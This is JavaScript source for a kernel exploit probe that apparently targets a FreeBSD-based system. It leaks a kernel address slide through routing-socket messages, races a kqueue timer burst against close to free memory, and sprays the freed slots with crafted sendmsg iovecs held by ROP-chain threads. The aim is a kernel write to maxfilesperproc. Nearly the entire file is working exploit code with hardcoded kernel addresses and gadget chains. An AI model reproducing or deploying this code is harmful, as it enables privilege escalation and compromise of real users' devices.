// probe399 — hardcoded slide fallback (0x5e220000) — two-attempt RTM leak — socketpair gate instead of pipe2 — N pipe-gated helper threads each hold one 112-byte iovec chunk.
//
// The helper sendmsg blocks indefinitely (probe392: it never returned), which
// is exactly what a persistent spray needs. Threads are created first and
// block on read(pipe): the main arms+closes the burst, then writes N bytes to
// release them. Each thread's sendmsg allocates a 112-byte zone-128 iovec
// chunk from the freed-hook pool and holds it. If the worker reads any held
// hook, the in-set thunk does write32(maxfilesperproc, 128).
//
// R0  kqA, kqC, AF_ROUTE, socketpair, pipe
// R1  fill socket buffer; RTM leak
// R2  calibration; baseline poll(129)
// R3  spawn N threads (block on pipe) -> arm burst on kqC -> close -> wake N
// R4  poll(129) -> EINVAL if write landed
// R5  poll(129) again
const SYS = { kqueue: 362, kevent: 363, close: 6, clock_gettime: 232, socket: 97, socketpair: 135, setsockopt: 105, sendto: 133, sendmsg: 28, write: 4, recvfrom2: 29, nanosleep: 240, poll: 209 };
const CLOCK_MONOTONIC = 4;
const K = 700, BASE_NS = 100000, CAL_NS = 200000;
const P399_SOL_SOCKET = 0xffff, P399_SO_SNDBUF = 0x1001, P399_SO_SNDTIMEO = 0x1005, P399_MSG_DONTWAIT = 0x80;
const P399_SCG = 0xffffffff83b5c310n, P399_RET180 = 0xffffffff80d08650n;
const P399_THUNK0 = 0xffffffff80472868n, P399_MAXF0 = 0xffffffff83b60428n;
const P399_BIG = 129, P399_VAL = 128, NT = 8;
let ch = 0, tsArr = 0, sv = 0, iov = 0, msg = 0, sndbuf = 0, timeo = 0;
let opt = 0, rtmts = 0, sleep50 = 0, parkTs = 0, buf8 = 0, wakebuf = 0, pipefds = 0;
let pbig = 0, clk0 = 0, clk1 = 0;
let kqA = -1, kqC = -1, rtmFd = -1, sv0 = -1, sv1 = -1, pipeRd = -1, pipeWr = -1;
let aNs = 1000, calOk = -1, leakOk = 1, P399_SLIDE = 0x5e220000n, rtmRecv = -2; let hardSlide = 1;
let basePoll = -2, post129 = -2, post129e = -1, late129 = -2, late129e = -1;
let armC = -2, closeC = -2, wake = -2;
const params = [];
function frac64(ns) {
  const n = BigInt(Math.max(1, Math.round(ns)));
  return (n << 64n) / 1000000000n;
}
function setTs(addr, sec, frac) { write64(addr, BigInt(sec)); write64(addr + 8, frac); }
function fillkev(base, count, ident0, tsAddr) {
  for (let i = 0; i < count; i++) {
    const b = base + i * 0x20;
    write64(b, BigInt(ident0 + i) & 0x7fffffffn);
    write32(b + 8, 0x0011fff1);
    write32(b + 0xc, 0);
    write64(b + 0x10, tsAddr);
    write64(b + 0x18, 0n);
  }
}
function fillCalib() {
  for (let i = 0; i < K; i++) setTs(tsArr + i * 16, 0, frac64(CAL_NS));
  fillkev(ch, K, 0x1000, 0);
  for (let i = 0; i < K; i++) write64(ch + i * 0x20 + 0x10, tsArr + i * 16);
}
function fillBurst() {
  const a = Math.max(1, Math.round(aNs));
  for (let i = 0; i < K; i++) {
    let d = BASE_NS + (K - 1 - i) * a;
    if (d > 900000000) d = 900000000;
    setTs(tsArr + i * 16, 0, frac64(d));
  }
  for (let i = 0; i < K; i++) {
    const b = ch + i * 0x20;
    write64(b, BigInt(0x1000 + i) & 0x7fffffffn);
    write32(b + 8, 0x0011fff1);
    write32(b + 0xc, 0);
    write64(b + 0x10, tsArr + i * 16);
    write64(b + 0x18, 0n);
  }
}
function writeRtmMsg() {
  for (let i = 0; i < 0x400; i++) write8(ch + i, 0);
  write16(ch + 0, 0x1f0);
  write8(ch + 2, 5); write8(ch + 3, 4);
  write32(ch + 12, 0x41); write32(ch + 20, 0x1234);
  write8(ch + 0x98, 0x58); write8(ch + 0x99, 2);
  write32(ch + 0x9c, 0x0100007f);
  write8(ch + 0xf0, 0xff); write8(ch + 0xf1, 28);
}
function buildIov() {
  const thunk = P399_THUNK0 + P399_SLIDE;
  const target = P399_MAXF0 + P399_SLIDE;
  const cancel = ((1n << 64n) - thunk + 1n) & 0xffffffffffffffffn;
  const low = BigInt(ch) & 0xffffn;
  const off = Number((BigInt(P399_VAL) - low) & 0xffffn);
  const pend = ch + off;
  for (let j = 0; j < 7; j++) { write64(iov + j * 16, 0n); write64(iov + j * 16 + 8, 0n); }
  write64(iov + 0 * 16, ch);     write64(iov + 0 * 16 + 8, cancel);
  write64(iov + 5 * 16, pend);   write64(iov + 5 * 16 + 8, thunk);
  write64(iov + 6 * 16, target); write64(iov + 6 * 16 + 8, 0n);
  write64(msg + 0x00, 0n); write32(msg + 0x08, 0);
  write64(msg + 0x10, iov); write64(msg + 0x18, 7n);
  write64(msg + 0x20, 0n); write32(msg + 0x28, 0); write32(msg + 0x2c, 0);
}
function buildBig() {
  for (let i = 0; i < P399_BIG; i++) {
    write32(pbig + i * 8, 0xffffffff);
    write32(pbig + i * 8 + 4, 0);
  }
}
function buildThreads(t) {
  for (let k = 0; k < NT; k++) {
    const st = malloc(0x400);
    const param = malloc(0x68);
    const tl = malloc(0x40);
    const ct = malloc(8);
    const pt = malloc(8);
    const hH = st + 0x200;
    const hb = [];
    const B = (x) => hb.push(x);
    B(t.pop_rax); B(t.ret);
    B(t.pop_rax); B(SYS.recvfrom2);
    B(t.pop_rdi); B(pipeRd);
    B(t.pop_rsi); B(buf8);
    B(t.pop_rdx); B(1);
    B(t.pop_rcx); B(0);
    B(t.pop_r8); B(0);
    B(t.pop_r9); B(0);
    B(t.syscall_wrapper);
    B(t.pop_rax); B(SYS.sendmsg);
    B(t.pop_rdi); B(sv0);
    B(t.pop_rsi); B(msg);
    B(t.pop_rdx); B(0);
    B(t.syscall_wrapper);
    const park = hb.length;
    B(t.pop_rax); B(SYS.nanosleep);
    B(t.pop_rdi); B(parkTs);
    B(t.pop_rsi); B(0);
    B(t.syscall_wrapper);
    B(t.pop_rsp); B(hH + park * 8);
    for (let i = 0; i < hb.length; i++) write64(hH + i * 8, hb[i]);
    write64(param + 0x00, t.pop_rax);
    write64(param + 0x10, st);
    write64(param + 0x18, 0x200);
    write64(param + 0x20, tl);
    write64(param + 0x30, ct);
    write64(param + 0x38, pt);
    params.push(param);
  }
}
function poc_prepare() {
  ch = malloc(K * 0x20);
  tsArr = malloc(K * 16);
  sv = malloc(8); iov = malloc(112); msg = malloc(0x30);
  sndbuf = malloc(8); timeo = malloc(16);
  opt = malloc(16); rtmts = malloc(16); sleep50 = malloc(16); parkTs = malloc(16);
  buf8 = malloc(8); wakebuf = malloc(16); pipefds = malloc(8); // gate socketpair fds
  pbig = malloc(P399_BIG * 8);
  clk0 = malloc(16); clk1 = malloc(16);
  write32(sndbuf, 1024);
  write64(timeo, 5n); write64(timeo + 8, 0n); // 5 s
  write32(opt, 5);
  write64(rtmts, 0n); write64(rtmts + 8, 20000000n);
  write64(sleep50, 0n); write64(sleep50 + 8, 50000000n);
  write64(parkTs, 100n); write64(parkTs + 8, 0n);
  for (let i = 0; i < 16; i++) write8(wakebuf + i, 0x41);
  globalThis.POC_ROUNDS = 6;
  globalThis.PROBE_OUTPUTS = [];
}
function poc_run() {
  const t = native_context.targets, R = globalThis.POC_ROUND;
  if (R === 0) return [
    { rax: SYS.kqueue, address: t.syscall_wrapper, args: [], tag: 'kqA' },
    { rax: SYS.kqueue, address: t.syscall_wrapper, args: [], tag: 'kqC' },
    { rax: SYS.socket, address: t.syscall_wrapper, args: [17, 3, 0], tag: 'rtm' },
    { rax: SYS.socketpair, address: t.syscall_wrapper, args: [1, 1, 0, sv], tag: 'socketpair' },
    { rax: SYS.socketpair, address: t.syscall_wrapper, args: [1, 1, 0, pipefds], tag: 'gatepair' },
    { address: t.errno_fn, args: [], tag: 'errno' }];
  if (R === 1) {
    writeRtmMsg();
    return [
      { rax: SYS.setsockopt, address: t.syscall_wrapper, args: [sv0, P399_SOL_SOCKET, P399_SO_SNDBUF, sndbuf, 4], tag: 'sndbuf' },
      { rax: SYS.setsockopt, address: t.syscall_wrapper, args: [sv0, P399_SOL_SOCKET, P399_SO_SNDTIMEO, timeo, 16], tag: 'sndtimeo' },
      { rax: SYS.sendto, address: t.syscall_wrapper, args: [sv0, ch, 0x8000, P399_MSG_DONTWAIT, 0, 0], tag: 'fillbig' },
      { rax: SYS.setsockopt, address: t.syscall_wrapper, args: [rtmFd, 0xffff, 0x20, opt, 16], tag: 'rtmsopt' },
      { rax: SYS.write, address: t.syscall_wrapper, args: [rtmFd, ch, 0x1f0], tag: 'rtmwrite1' },
      { rax: SYS.nanosleep, address: t.syscall_wrapper, args: [rtmts, 0], tag: 'rtmsleep1' },
      { rax: SYS.recvfrom, address: t.syscall_wrapper, args: [rtmFd, ch + 0x400, 0x1000, 0, 0, 0], tag: 'rtmrecv1' },
      { rax: SYS.write, address: t.syscall_wrapper, args: [rtmFd, ch, 0x1f0], tag: 'rtmwrite2' },
      { rax: SYS.nanosleep, address: t.syscall_wrapper, args: [rtmts, 0], tag: 'rtmsleep2' },
      { rax: SYS.recvfrom, address: t.syscall_wrapper, args: [rtmFd, ch + 0x400, 0x1000, 0, 0, 0], tag: 'rtmrecv2' },
      { rax: SYS.close, address: t.syscall_wrapper, args: [rtmFd], tag: 'rtmclose' },
      { address: t.errno_fn, args: [], tag: 'errno' }];
  }
  if (R === 2) {
    fillCalib(); buildBig();
    return [
      { rax: SYS.clock_gettime, address: t.syscall_wrapper, args: [CLOCK_MONOTONIC, clk0], tag: 'clk0' },
      { rax: SYS.kevent, address: t.syscall_wrapper, args: [kqA, ch, K, 0, 0, 0], tag: 'calArm' },
      { rax: SYS.clock_gettime, address: t.syscall_wrapper, args: [CLOCK_MONOTONIC, clk1], tag: 'clk1' },
      { rax: SYS.close, address: t.syscall_wrapper, args: [kqA], tag: 'calClose' },
      { rax: SYS.poll, address: t.syscall_wrapper, args: [pbig, P399_BIG, 0], tag: 'basePoll' },
      { address: t.errno_fn, args: [], tag: 'errno' }];
  }
  if (R === 3) {
    if (!leakOk) return [{ address: t.errno_fn, args: [], tag: 'errno' }];
    fillBurst(); buildIov();
    const lk = Number(t.errno_fn) - OFFSETS.lk_errno;
    const thrNew = lk + 0x1d470;
    if (params.length === 0) buildThreads(t);
    const plan = [];
    for (let k = 0; k < NT; k++) plan.push({ address: thrNew, args: [params[k], 0x68], tag: 'thr' + k });
    plan.push({ rax: SYS.kevent, address: t.syscall_wrapper, args: [kqC, ch, K, 0, 0, 0], tag: 'armC' });
    plan.push({ rax: SYS.close, address: t.syscall_wrapper, args: [kqC], tag: 'closeC' });
    plan.push({ rax: SYS.sendto, address: t.syscall_wrapper, args: [pipeWr, wakebuf, NT, 0, 0, 0], tag: 'wake' });
    plan.push({ rax: SYS.nanosleep, address: t.syscall_wrapper, args: [sleep50, 0], tag: 'sleep' });
    plan.push({ address: t.errno_fn, args: [], tag: 'errno' });
    return plan;
  }
  if (R === 4) {
    buildBig();
    return [
      { rax: SYS.poll, address: t.syscall_wrapper, args: [pbig, P399_BIG, 0], tag: 'post129' },
      { address: t.errno_fn, args: [], tag: 'errno' }];
  }
  return [
    { rax: SYS.poll, address: t.syscall_wrapper, args: [pbig, P399_BIG, 0], tag: 'late129' },
    { address: t.errno_fn, args: [], tag: 'errno' }];
}
function poc_done() {
  const v = globalThis.POC_PREV, R = globalThis.POC_ROUND;
  const num = (x) => (x === null || x === undefined ? -2 : Number(BigInt.asIntN(64, x)));
  const errnoAt = (p) => { try { return read_uint32(read_memory(Number(BigInt.asUintN(64, p)), 4, 'e'), 0); } catch (x) { return -1; } };
  if (R === 0) {
    kqA = num(v[1]); kqC = num(v[2]); rtmFd = num(v[3]);
    try {
      sv0 = read_uint32(read_memory(sv, 4, 's'), 0); sv1 = read_uint32(read_memory(sv + 4, 4, 's'), 0);
      pipeRd = read_uint32(read_memory(pipefds, 4, 's'), 0); pipeWr = read_uint32(read_memory(pipefds + 4, 4, 's'), 0);
    } catch (x) {}
    return false;
  }
  if (R === 1) {
    rtmRecv = num(v[10]);
    try {
      const a = BigInt.asUintN(64, read64(ch + 0x400 + 0x170));
      const b = BigInt.asUintN(64, read64(ch + 0x400 + 0x180));
      const s1 = a - P399_SCG, s2 = b - P399_RET180;
      const ok = (x) => x >= 0n && x < 0x80000000n;
      if (ok(s1) && s1 === s2) { P399_SLIDE = s1; leakOk = 1; hardSlide = 0; } else { leakOk = 1; hardSlide = 1; }
      beacon('P399L', `recv=${rtmRecv}|slide=0x${P399_SLIDE.toString(16)}|ok=${leakOk}|hard=${hardSlide}`);
    } catch (x) { leakOk = 1; hardSlide = 1; beacon('P399L', `recv=${rtmRecv}|hard=${hardSlide}`); }
    return false;
  }
  if (R === 2) {
    try {
      const s0 = Number(BigInt.asUintN(64, read64(clk0)));
      const n0 = Number(BigInt.asUintN(64, read64(clk0 + 8)));
      const s1t = Number(BigInt.asUintN(64, read64(clk1)));
      const n1 = Number(BigInt.asUintN(64, read64(clk1 + 8)));
      const dt = (s1t - s0) * 1e9 + (n1 - n0);
      if (dt > 0 && dt < 1e9) { aNs = dt / K; calOk = 1; } else calOk = 0;
    } catch (x) { calOk = -1; }
    basePoll = num(v[5]);
    beacon('P399CAL', `a=${aNs.toFixed(2)}ns|ok=${calOk}|basePoll129=${basePoll}`);
    return false;
  }
  if (R === 3) {
    armC = num(v[NT + 1]); closeC = num(v[NT + 2]); wake = num(v[NT + 3]);
    beacon('P399B', `armC=${armC}|closeC=${closeC}|wake=${wake}|sv=${sv0},${sv1}|pipe=${pipeRd},${pipeWr}`);
    return false;
  }
  if (R === 4) {
    post129 = num(v[1]);
    const ep = v[2]; if (ep !== null && ep !== undefined) post129e = errnoAt(ep);
    beacon('P399P', `post129=${post129}/${post129e}`);
    return false;
  }
  late129 = num(v[1]);
  const ep = v[2]; if (ep !== null && ep !== undefined) late129e = errnoAt(ep);
  beacon('P399LATE', `late129=${late129}/${late129e}`);
  return false;
}
function poc_finish() {
  beacon('P399', `slide=0x${P399_SLIDE.toString(16)}|leak=${leakOk}|hard=${hardSlide}|a=${aNs.toFixed(1)}|base=${basePoll}|armC=${armC}|closeC=${closeC}|wake=${wake}|post129=${post129}/${post129e}|late=${late129}/${late129e}`);
}
